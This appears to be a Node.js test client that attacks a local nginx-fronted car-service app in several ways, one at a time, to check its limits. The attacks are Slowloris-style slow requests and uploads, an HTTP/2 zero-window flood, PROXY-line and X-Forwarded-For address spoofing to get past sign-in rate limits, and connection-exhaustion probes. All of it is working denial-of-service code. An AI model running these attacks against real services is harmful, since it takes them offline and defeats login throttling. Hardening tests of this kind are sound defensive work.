// A client that misbehaves, from one address. The files next to this one start it for one attack at a time.
import http2 from 'node:http2';
import net from 'node:net';
import tls from 'node:tls';

const HTTPS = 'https://carservice.test:8443';
const trustAnyone = { servername: 'carservice.test', rejectUnauthorized: false };
const wait = (seconds) => new Promise((resolve) => setTimeout(resolve, seconds * 1000));

function connect(host, port) {
  const socket = net.connect({ host, port });
  socket.answer = '';
  socket.on('data', (data) => (socket.answer += data));
  socket.on('error', () => {});
  return socket;
}

const attacks = {
  // 200 requests that send one byte of their body every three seconds, and one that never finishes its headers.
  async slow(seconds) {
    const head = connect('web', 8080);
    head.write('GET / HTTP/1.1\r\nHost: web\r\n');
    const started = Date.now();
    head.on('close', () => (head.lasted = Math.round((Date.now() - started) / 1000)));
    await wait(0.5);
    const bodies = Array.from({ length: 200 }, () => connect('web', 8080));
    for (const body of bodies) {
      body.write('POST /api/v1/auth/login HTTP/1.1\r\nHost: web\r\nContent-Type: application/json\r\nContent-Length: 60000\r\n\r\n{');
    }
    setInterval(() => head.destroyed || head.write('X-Slow: 1\r\n'), 1000);
    setInterval(() => bodies.forEach((body) => body.destroyed || body.answer || body.write('x')), 3000);
    await wait(seconds);
    const refused = bodies.filter((body) => body.answer.startsWith('HTTP/1.1 429'));
    const closed = bodies.filter((body) => body.destroyed && !body.answer);
    console.log('held', 200 - refused.length - closed.length, 'refused', refused.length, 'closed', closed.length, 'head', head.lasted ?? 'open');
    console.log(refused[0]?.answer);
  },

  // 30 requests for the copy of a phone that never finish. Prints how many nginx keeps, what the same address gets for
  // another request in the meantime, and the answer to one that was refused.
  async copies(seconds, origin) {
    const copies = Array.from({ length: 30 }, () => connect('web', 8080));
    for (const copy of copies) {
      copy.write(`GET /api/v1/offline-copy HTTP/1.1\r\nHost: web\r\nOrigin: ${origin}\r\nContent-Length: 60000\r\n\r\n{`);
    }
    setInterval(() => copies.forEach((copy) => copy.destroyed || copy.answer || copy.write('x')), 3000);
    await wait(2);
    const other = await fetch('http://web:8080/api/v1/auth/csrf');
    await wait(seconds);
    const kept = copies.filter((copy) => !copy.answer && !copy.destroyed);
    const refused = copies.filter((copy) => copy.answer.startsWith('HTTP/1.1 429'));
    console.log('held', kept.length, 'refused', refused.length, 'other', other.status);
    console.log(refused[0]?.answer);
  },

  // 18 uploads that send most of their 10 MB and then one byte a second. Prints how many nginx keeps.
  async uploads(seconds, token) {
    const files = Array.from({ length: 18 }, () => connect('web', 8080));
    for (const file of files) {
      file.write(
        'POST /api/v1/uploads/attachments HTTP/1.1\r\nHost: web\r\nContent-Type: image/jpeg\r\n' +
          `Content-Length: 10485760\r\nAuthorization: Bearer ${token}\r\n\r\n`,
      );
    }
    await wait(1);
    const kept = () => files.filter((file) => !file.answer && !file.destroyed);
    kept().forEach((file) => file.write(Buffer.alloc(9_500_000)));
    setInterval(() => kept().forEach((file) => file.write('x')), 1000);
    await wait(seconds);
    console.log(kept().length);
  },

  // Three photos of 10 MB at the same time, several rounds of them. Prints the status of each.
  async photos(rounds, token, vehicle) {
    const photo = Buffer.alloc(10_000_000);
    photo.set([0xff, 0xd8, 0xff, 0xe0]);
    const answers = [];
    const send = async () => {
      for (let n = 0; n < rounds; n++) {
        const answer = await fetch(`http://web:8080/api/v1/uploads/attachments?vehicleId=${vehicle}&fileName=Zmarkfile.jpg`, {
          method: 'POST',
          headers: { authorization: `Bearer ${token}`, 'content-type': 'image/jpeg' },
          body: photo,
        });
        await answer.arrayBuffer();
        answers.push(answer.status);
      }
    };
    await Promise.all([send(), send(), send()]);
    console.log(...answers);
  },

  // 300 HTTP/2 connections that ask and never take an answer. nginx has to keep what it cannot send. Each connection
  // is opened again when it closes.
  async flood(seconds, ...paths) {
    const open = () => {
      const connection = http2.connect(HTTPS, { ...trustAnyone, settings: { initialWindowSize: 0 } });
      connection.on('error', () => {});
      connection.on('close', () => setTimeout(open, 200));
      for (let n = 0; n < 128; n++) {
        connection.request({ ':path': paths[n % paths.length], 'accept-encoding': 'gzip' }).on('error', () => {});
      }
    };
    for (let n = 0; n < 300; n++) open();
    await wait(seconds);
  },

  // How many quiet connections stay open: 150 to one port, 150 to the other, and 80 to each at the same time.
  async connections() {
    const kept = [];
    for (const [on8443, on8080] of [[150, 0], [0, 150], [80, 80]]) {
      const sockets = Array.from({ length: on8443 + on8080 }, (_, n) => connect('carservice.test', n < on8443 ? 8443 : 8080));
      await wait(2);
      kept.push(sockets.filter((socket) => !socket.destroyed && !socket.connecting).length);
      sockets.forEach((socket) => socket.destroy());
      await wait(1);
    }
    console.log(...kept);
  },

  // A request to the API behind a PROXY line that claims another address, on both ports.
  async proxyLine() {
    const request = 'GET /api/v1/auth/csrf HTTP/1.1\r\nHost: carservice.test\r\n\r\n';
    const plain = connect('carservice.test', 8080);
    plain.write(`PROXY TCP4 203.0.113.7 192.0.2.1 5555 8080\r\n${request}`);
    const below = connect('carservice.test', 8443);
    below.write('PROXY TCP4 203.0.113.7 192.0.2.1 5555 8443\r\n');
    const secure = tls.connect({ ...trustAnyone, socket: below }, () => secure.write(request));
    let answer = '';
    secure.on('data', (data) => (answer += data)).on('error', () => {});
    await wait(2);
    console.log('8080:', plain.answer.split('\r\n')[0] || 'closed', '8443:', answer.split('\r\n')[0] || 'closed');
  },

  // Sign-ins that each claim another address, until one is refused.
  async signIns() {
    const connection = http2.connect(HTTPS, trustAnyone);
    const signIn = (n) =>
      new Promise((resolve, reject) => {
        const request = connection.request({
          ':method': 'POST',
          ':path': '/api/v1/auth/login',
          'content-type': 'application/json',
          'x-forwarded-for': `203.0.113.${n}`,
          forwarded: `for=203.0.113.${n}`,
        });
        request.on('response', (headers) => resolve(headers[':status'])).on('error', reject);
        request.resume();
        request.end(JSON.stringify({ email: `somebody${n}@nord.test`, password: 'wrong' }));
      });
    let status;
    for (let n = 1; n <= 40 && status !== 429; n++) status = await signIn(n);
    console.log(status);
  },
};

const [name, seconds, ...rest] = process.argv.slice(2);
await attacks[name](Number(seconds), ...rest);
process.exit();
